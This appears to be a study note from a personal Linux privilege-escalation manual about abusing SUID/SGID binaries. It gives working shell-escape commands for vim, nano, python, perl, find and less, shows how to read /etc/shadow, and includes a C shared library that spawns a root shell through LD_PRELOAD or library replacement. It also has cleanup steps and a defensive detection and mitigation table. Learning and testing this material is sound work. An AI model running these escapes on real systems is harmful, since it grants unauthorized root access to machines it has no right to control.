# Special Permissions (SUID/SGID) — Privilege Escalation
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ LINPE_HUB]]

> [!TLDR]
> **WHEN:** Binaries have the SUID (Set User ID) or SGID (Set Group ID) bits set, especially non-standard binaries or known GTFOBins candidates.
>
> **FLOW:** ENUMERATE → IDENTIFY BINARY → MATCH GTFOBINS/VECTOR → EXPLOIT → VERIFY → CLEANUP
>
> **PRIMARY CHECKS:** `find / -perm -4000` → `find / -perm -2000` → `ldd` / `strings` analysis
>
> **GOAL:** Execute code with the file owner's (usually `root`) or group's elevated privileges, bypassing standard access controls.

---

## 🎯 OBJECTIVE

Exploit misconfigured SUID/SGID permissions on Linux binaries to execute code with elevated privileges. The SUID bit (`s` in user execute position) allows a program to run with the privileges of the file owner, while SGID (`s` in group execute position) grants the privileges of the file's group. When applied to interpreters, editors, or utilities, this creates direct privilege escalation vectors.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Find all SUID binaries (owner execution)
find / -type f -perm -4000 2>/dev/null

# Find all SGID binaries (group execution)
find / -type f -perm -2000 2>/dev/null

# Find binaries with BOTH SUID and SGID
find / -type f -perm -6000 2>/dev/null

# Detailed listing of SUID files owned by root
find / -user root -perm -4000 -exec ls -ldb {} \; 2>/dev/null
```

## Manual

### Common Locations Analysis
```bash
# Focus on typical binary paths for faster enumeration
find /bin /usr/bin /sbin /usr/sbin /usr/local/bin /usr/local/sbin -perm -4000 2>/dev/null
find /home /opt /tmp -perm -4000 2>/dev/null  # Custom/non-standard paths
```

### Custom Binary Analysis
```bash
# If an unknown/custom SUID binary is found:
file /path/to/suid_binary
strings /path/to/suid_binary | grep -i "root\|flag\|bash\|sh"
ltrace /path/to/suid_binary 2>/dev/null
strace /path/to/suid_binary 2>/dev/null
```

### Shared Library Dependency Check
```bash
# Check for library dependencies
ldd /path/to/suid_binary

# Identify if any linked libraries are in writable locations
ldd /path/to/suid_binary | grep "=> /" | awk '{print $3}' | xargs ls -la 2>/dev/null
```

> [!CHECK]  
> **Permission Symbols:**
> - `rwsr-xr-x` → **SUID** is set (`s` in owner execute position).
> - `rwxr-sr-x` → **SGID** is set (`s` in group execute position).
> - `rwsr-sr-x` → **Both** SUID and SGID are set.
> 
> **Question:** Is this a standard system binary, a known GTFOBin, or a custom application?

---

# 🧭 02 — DECISION TREE

```text
                     SUID/SGID BINARY FOUND
                          │
                          ▼
                 Is it a known GTFOBin?
                 (vim, python, find, less, etc.)
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Consult GTFOBins   Is it a custom binary?
              for exact syntax          │
                    │                  YES
                    │                   │
                    ▼                   ▼
              Execute escape      Analyze with strings/ltrace
                    │                   │
                    │                   ▼
                    │            Does it call external 
                    │            commands/libraries?
                    │                   │
                    │                  YES
                    │                   │
                    │                   ▼
                    │            Hijack PATH or 
                    │            Shared Library (LD)
                    │                   │
                    └─────────┬─────────┘
                              ▼
                            ROOT
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Text Editors (vim, nano, vi)

> [!WHEN]  
> A text editor has the SUID bit set, allowing it to read/write any file and spawn shells with root privileges.

### CHECK

```bash
find / -name "vim" -o -name "nano" -o -name "vi" | xargs -I {} find {} -perm -4000 2>/dev/null
```

### EXPLOIT — Vim

```bash
# Spawn root shell directly
/usr/bin/vim -c ':!/bin/bash'

# OR read/write restricted files
/usr/bin/vim /etc/shadow
```

### EXPLOIT — Nano

```bash
/usr/bin/nano
# Press Ctrl+R (Read File)
# Press Ctrl+X (Execute Command)
# Type: reset; bash 1>&0 2>&0
```

### VERIFY

```bash
id
whoami
```

> [!SUCCESS]  
> Expected elevated context: `uid=0(root) gid=0(root)`

---

## Attack Vector 2 — Interpreters (python, perl, ruby)

> [!WHEN]  
> A scripting language interpreter has the SUID bit set, allowing arbitrary code execution as the file owner.

### CHECK

```bash
find / -name "python*" -o -name "perl" -o -name "ruby" | xargs -I {} find {} -perm -4000 2>/dev/null
```

### EXPLOIT — Python

```bash
/usr/bin/python3 -c "import os; os.setuid(0); os.system('/bin/bash')"
# OR
/usr/bin/python3 -c "import pty; pty.spawn('/bin/bash')"
```

### EXPLOIT — Perl

```bash
/usr/bin/perl -e 'use POSIX; POSIX::setuid(0); exec "/bin/bash";'
```

---

## Attack Vector 3 — System Utilities (find, less, more)

> [!WHEN]  
> Utilities that support command execution or shell escapes have the SUID bit set.

### CHECK

```bash
find / -name "find" -o -name "less" -o -name "more" | xargs -I {} find {} -perm -4000 2>/dev/null
```

### EXPLOIT — Find

```bash
# Execute shell via -exec flag
/usr/bin/find . -exec /bin/bash \; -quit
```

### EXPLOIT — Less / More

```bash
/usr/bin/less /etc/passwd
# Type inside less: !/bin/bash
```

---

## Attack Vector 4 — Shared Library Hijacking

> [!WHEN]  
> A custom SUID binary depends on a shared library located in a writable directory, or relies on a relative path for execution.

### CHECK

```bash
# Check dependencies
ldd /opt/custom/suid_binary

# Look for "not found" or writable paths (e.g., /tmp, /home/user)
```

### EXPLOIT — Library Hijacking

```bash
# 1. Create malicious shared library (e.g., hijacking libc.so.6 or a custom lib)
cat > /tmp/evil.c << 'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

void __attribute__((constructor)) init() {
    setuid(0);
    setgid(0);
    system("/bin/bash -p");
}
EOF

# 2. Compile as shared object
gcc -shared -fPIC -o /tmp/evil.so /tmp/evil.c

# 3. Exploit via LD_PRELOAD (if env_keep allows) or by replacing the writable library
sudo LD_PRELOAD=/tmp/evil.so /opt/custom/suid_binary
# OR
cp /tmp/evil.so /writable/path/libcustom.so
/opt/custom/suid_binary
```

---

# 🧪 04 — VERIFICATION

After exploitation:

```bash
id
whoami
cat /root/root.txt  # If applicable
```

> [!SUCCESS]  
> Confirm that the security context actually changed to `root` (uid=0) or the target group.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Remove SUID bits from modified binaries and clean up temporary exploit files where the engagement requires cleanup.

### Remove SUID Bit

```bash
# Remove SUID from a binary
chmod u-s /path/to/binary

# Remove SGID from a binary
chmod g-s /path/to/binary
```

### Remove Exploit Artifacts

```bash
rm /tmp/evil.so
rm /tmp/evil.c
rm /tmp/rootbash  # If SUID bash was created
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
SUID / SGID EXPLOITATION
│
├── Standard GTFOBin (vim, python, find, less)?
│      └── YES → Execute GTFOBins payload → ROOT
│
├── Custom binary?
│      └── YES → Run `strings` / `ltrace` / `strace`
│             │
│             ├── Calls external command? → PATH Hijacking
│             └── Loads external library? → Shared Library Hijacking
│
└── SGID only?
       └── YES → Target group-owned files (e.g., shadow, specific logs)
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Find SUID files|`find / -type f -perm -4000 2>/dev/null`|
|Find SGID files|`find / -type f -perm -2000 2>/dev/null`|
|Find non-standard SUID|`find /home /opt /tmp -perm -4000 2>/dev/null`|
|Vim SUID escape|`vim -c ':!/bin/bash'`|
|Nano SUID escape|`Ctrl+R` → `Ctrl+X` → `reset; bash 1>&0 2>&0`|
|Find SUID escape|`find . -exec /bin/bash \; -quit`|
|Python SUID escape|`python3 -c "import os; os.setuid(0); os.system('/bin/bash')"`|
|Less SUID escape|`less /etc/passwd` → `!/bin/bash`|
|Check dependencies|`ldd /path/to/suid_binary`|
|Analyze binary|`strings /path/to/suid_binary`|
|Remove SUID|`chmod u-s /path/to/binary`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|SUID GTFOBins|Audit logs for execution of interpreters/editors as root|Remove SUID bit from unnecessary binaries (`chmod u-s`)|
|Custom SUID Binaries|File Integrity Monitoring (FIM) alerts on `/opt` or `/home`|Avoid SUID on custom scripts; use `sudo` with strict rules instead|
|Library Hijacking|Auditd rules on `execve` with `LD_PRELOAD` or unusual library loads|Mount `/tmp` and `/var/tmp` as `noexec`, `nosuid`|
|SGID Abuse|Unexpected access to group-restricted files (e.g., `shadow`)|Regularly audit SGID binaries and restrict group memberships|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "SUID exists."**
> 
> The vulnerability is **a binary with the SUID/SGID bit that possesses functionality (shell escapes, command execution, or external dependencies) that can be subverted to execute arbitrary code as the file owner.**

> [!TLDR]  
> **1. Find SUID/SGID files → 2. Filter for GTFOBins or custom binaries → 3. Analyze behavior (`strings`/`ldd`) if custom → 4. Execute escalation vector → 5. Verify root → 6. Clean up.**

> [!WARNING]  
> **Always cross-reference with GTFOBins:** If you find an unfamiliar binary with SUID, run `strings` on it first. If it's a known tool, immediately check [gtfobins.github.io](https://gtfobins.github.io/) for the SUID-specific exploitation method, as standard execution may differ from SUID execution.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ LINPE_HUB]]  ·  Manual home → [[README]]

> [!NOTE] 🔗 Related
> [[🦸 01_SudoRights Abuse]] · [[🧢 03_Capabilities]]
